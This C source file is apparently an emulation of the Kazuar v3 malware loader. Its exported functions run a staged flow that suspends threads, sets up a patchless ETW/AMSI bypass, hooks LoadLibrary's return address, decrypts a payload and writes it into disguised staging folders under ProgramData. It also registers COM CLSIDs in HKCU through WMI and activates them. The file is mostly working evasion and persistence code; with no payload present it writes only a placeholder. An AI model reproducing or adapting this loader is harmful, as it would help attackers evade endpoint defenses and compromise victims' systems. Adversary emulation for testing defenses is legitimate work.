// dllmain.c — Kazuar v3 Loader Simulation Entry Point
// Exports: Fxmbrfqx, Qtupnngh, Iotnj, Waoqmz (matching blog analysis)
#include "global.h"

#define STAGING_DIR   L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers"
#define PAYLOAD_NAME  L"jtjdypzmb.yqg"
#define PAYLOAD_PATH  STAGING_DIR L"\\" PAYLOAD_NAME

void ExecuteStage1Payload(void) {
    DebugLog("[Stage1] ========== COM Payload Operations ==========");

#ifdef ENABLE_DECRYPT_PAYLOAD
    DebugLog("[Stage1] Step A: Decrypt payload file (AES-256-CBC)");
    BYTE* pDecrypted = NULL;
    DWORD cbDecrypted = 0;
    WCHAR wszPath[MAX_PATH];
    GetModuleFileNameW(g_hDllInstance, wszPath, MAX_PATH);
    WCHAR* p = wcsrchr(wszPath, L'\\');
    if (p) wcscpy_s(p + 1, MAX_PATH - (p - wszPath + 1), L"encrypted_payload.bin");

    CHAR pathMsg[512];
    _snprintf_s(pathMsg, sizeof(pathMsg), _TRUNCATE, "[Stage1]   Payload path: %ls", wszPath);
    DebugLog(pathMsg);

    if (DecryptPayloadFile(wszPath, &pDecrypted, &cbDecrypted)) {
        CHAR sizeMsg[128];
        _snprintf_s(sizeMsg, sizeof(sizeMsg), _TRUNCATE,
            "[Stage1]   Decrypt OK -> %u bytes plaintext", cbDecrypted);
        DebugLog(sizeMsg);
    } else {
        DebugLog("[Stage1]   Decrypt FAILED or file not found (using placeholder)");
    }
#endif

#ifdef ENABLE_WMI_REGISTRY
    DebugLog("[Stage1] Step B: Copy ADODB.Stream CLSID to HKCU via WMI");
    if (CopyADODBStreamRegistration())
        DebugLog("[Stage1]   ADODB.Stream reg copy OK");
    else
        DebugLog("[Stage1]   ADODB.Stream reg copy FAILED");
#endif

#ifdef ENABLE_COM_FOLDER
    DebugLog("[Stage1] Step C: Create staging folders via Shell COM (explorer.exe)");
    DebugLog("[Stage1]   Creating C:\\ProgramData\\WindowsSupport...");
    CreateFolderViaCOM(L"C:\\ProgramData", L"WindowsSupport");
    DebugLog("[Stage1]   Creating ...\\Packages...");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport", L"Packages");
    DebugLog("[Stage1]   Creating ...\\Drivers...");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport\\Packages", L"Drivers");
#endif

#ifdef ENABLE_ADODB_WRITE
    DebugLog("[Stage1] Step D: Write payload to disk via ADODB.Stream COM");
    {
        CHAR writeMsg[512];
        _snprintf_s(writeMsg, sizeof(writeMsg), _TRUNCATE,
            "[Stage1]   Target: %ls", PAYLOAD_PATH);
        DebugLog(writeMsg);
#ifdef ENABLE_DECRYPT_PAYLOAD
        if (pDecrypted && cbDecrypted > 0) {
            _snprintf_s(writeMsg, sizeof(writeMsg), _TRUNCATE,
                "[Stage1]   Writing decrypted payload (%u bytes)", cbDecrypted);
            DebugLog(writeMsg);
            WriteFileViaADODB(PAYLOAD_PATH, pDecrypted, cbDecrypted);
        } else
#endif
        {
            const BYTE marker[] = "KAZUAR_SIM_STAGE2_PLACEHOLDER";
            DebugLog("[Stage1]   Writing placeholder marker (no real payload)");
            WriteFileViaADODB(PAYLOAD_PATH, marker, sizeof(marker));
        }
    }
#endif

#ifdef ENABLE_WMI_REGISTRY
    DebugLog("[Stage1] Step E: Register 3 COM CLSIDs in HKCU via WMI (wmiprvse.exe)");
    DebugLog("[Stage1]   CLSID 1: {D6BCEDD7-...} -> InprocServer32 = mscoree.dll");
    RegisterCOMClass(L"{D6BCEDD7-8E53-4769-9826-24954C975AAC}", PAYLOAD_PATH);
    DebugLog("[Stage1]   CLSID 2: {045CE7DB-...} -> InprocServer32 = mscoree.dll");
    RegisterCOMClass(L"{045CE7DB-2160-4067-BB86-0D54E20FA95D}", PAYLOAD_PATH);
    DebugLog("[Stage1]   CLSID 3: {5806CA31-...} -> InprocServer32 = mscoree.dll");
    RegisterCOMClass(L"{5806CA31-7A57-4125-AC69-4D597BD5FE38}", PAYLOAD_PATH);
#endif

#ifdef ENABLE_COM_ACTIVATE
    DebugLog("[Stage1] Step F: Activate 3 COM CLSIDs (CoCreateInstance LOCAL_SERVER -> dllhost.exe)");
    ActivateCOMClasses();
#endif

#ifdef ENABLE_DECRYPT_PAYLOAD
    if (pDecrypted) {
        DebugLog("[Stage1] Freeing decrypted payload buffer");
        FreeDecryptedPayload(pDecrypted);
    }
#endif

    DebugLog("[Stage1] ========== COM Payload Operations DONE ==========");
}

// --- DllMain: minimal init, capture HINSTANCE ---
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        g_hDllInstance = hinstDLL;
        DebugLog("====== hpbprndiLOC.dll loaded (DllMain DLL_PROCESS_ATTACH) ======");
        CHAR pidMsg[128];
        _snprintf_s(pidMsg, sizeof(pidMsg), _TRUNCATE,
            "  Host PID: %lu, TID: %lu", GetCurrentProcessId(), GetCurrentThreadId());
        DebugLog(pidMsg);
    }
    if (fdwReason == DLL_PROCESS_DETACH) {
        DebugLog("====== hpbprndiLOC.dll unloading (DLL_PROCESS_DETACH) ======");
        CloseLogFile();
    }
    return TRUE;
}

// --- Export: Qtupnngh — Main entry (full Stage 1 flow) ---
// rundll32 usage: rundll32.exe hpbprndiLOC.dll,Qtupnngh
__declspec(dllexport)
void CALLBACK Qtupnngh(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("");
    DebugLog("====== Kazuar v3 Loader — Stage 1 (export: Qtupnngh) ======");
    DebugLog("  Full flow: Suspend -> Bypass -> Decrypt -> WMI -> COM -> Activate");
    DebugLog("");

    DebugLog("[Qtupnngh] CoInitializeEx(COINIT_MULTITHREADED)...");
    HRESULT hrCom = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (SUCCEEDED(hrCom))
        DebugLog("[Qtupnngh] COM initialized OK");
    else {
        CHAR comMsg[128];
        _snprintf_s(comMsg, sizeof(comMsg), _TRUNCATE,
            "[Qtupnngh] COM init result: 0x%08X (may already be initialized)", hrCom);
        DebugLog(comMsg);
    }

#ifdef ENABLE_THREAD_SUSPEND
    DebugLog("[Qtupnngh] Step 0: Suspending other threads...");
    SuspendOtherThreads();
#else
    DebugLog("[Qtupnngh] Thread suspend: DISABLED in this build");
#endif

#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)
    DebugLog("[Qtupnngh] Step 1: Patchless ETW/AMSI bypass (Hardware Breakpoints)");
    BOOL bEtw = FALSE, bAmsi = FALSE;
#ifdef ENABLE_ETW_BYPASS
    bEtw = TRUE;
    DebugLog("[Qtupnngh]   ETW bypass: ENABLED");
#endif
#ifdef ENABLE_AMSI_BYPASS
    bAmsi = TRUE;
    DebugLog("[Qtupnngh]   AMSI bypass: ENABLED");
#endif
    if (SetupPatchlessBypass(bEtw, bAmsi))
        DebugLog("[Qtupnngh]   Bypass setup OK");
    else
        DebugLog("[Qtupnngh]   Bypass setup FAILED");
#else
    DebugLog("[Qtupnngh] ETW/AMSI bypass: DISABLED in this build");
#endif

#ifdef ENABLE_CONTROL_FLOW_REDIRECT
    DebugLog("[Qtupnngh] Step 2: Control Flow Redirection (LoadLibrary return hook)");
    TargetFunction();
    g_pTargetAddress = (UINT_PTR)SearchTargetAddress((LPCVOID)g_pNearTargetAddress);
    if (!g_pTargetAddress) {
        DebugLog("[Qtupnngh]   SearchTargetAddress FAILED");
        goto done;
    }
    CHAR cfrMsg[256];
    _snprintf_s(cfrMsg, sizeof(cfrMsg), _TRUNCATE,
        "[Qtupnngh]   Target address: 0x%llX", (unsigned long long)g_pTargetAddress);
    DebugLog(cfrMsg);

    g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
    if (!g_pReturnLoadLibrary) {
        DebugLog("[Qtupnngh]   GetLoadLibraryReturnAddress FAILED");
        goto done;
    }
    _snprintf_s(cfrMsg, sizeof(cfrMsg), _TRUNCATE,
        "[Qtupnngh]   LoadLibrary return addr: 0x%llX", (unsigned long long)g_pReturnLoadLibrary);
    DebugLog(cfrMsg);

    g_lpSavedBytes = SaveOriginalBytes((LPCVOID)g_pReturnLoadLibrary, 13);
    if (!g_lpSavedBytes) {
        DebugLog("[Qtupnngh]   SaveOriginalBytes FAILED");
        goto done;
    }
    DebugLog("[Qtupnngh]   Original bytes saved (13 bytes)");
    DebugLog("[Qtupnngh]   Hooking return address -> redirect to payload...");
    HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress);
#else
    DebugLog("[Qtupnngh] CFR: DISABLED -> calling ExecuteStage1Payload() directly");
    ExecuteStage1Payload();
#endif

done:
#ifdef ENABLE_THREAD_SUSPEND
    DebugLog("[Qtupnngh] Resuming other threads...");
    ResumeOtherThreads();
#endif

    CoUninitialize();
    DebugLog("[Qtupnngh] CoUninitialize() done");

    DebugLog("");
    DebugLog("====== Stage 1 COMPLETE ======");
    DebugLog("");
}

// --- Export: Fxmbrfqx — Thread suspend/resume ---
__declspec(dllexport)
void CALLBACK Fxmbrfqx(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("[Fxmbrfqx] Thread suspend/resume demo entry");
#ifdef ENABLE_THREAD_SUSPEND
    SuspendOtherThreads();
    DebugLog("[Fxmbrfqx] Threads suspended — sleeping 3s for demo...");
    Sleep(3000);
    ResumeOtherThreads();
    DebugLog("[Fxmbrfqx] Threads resumed — demo done");
#else
    DebugLog("[Fxmbrfqx] Thread suspend DISABLED in this build");
#endif
}

// --- Export: Iotnj — Stub (observed in blog, purpose unknown) ---
__declspec(dllexport)
void CALLBACK Iotnj(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("[Iotnj] Export called (stub — no implementation in simulation)");
}

// --- Export: Waoqmz — Stub (observed in blog, purpose unknown) ---
__declspec(dllexport)
void CALLBACK Waoqmz(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("[Waoqmz] Export called (stub — no implementation in simulation)");
}
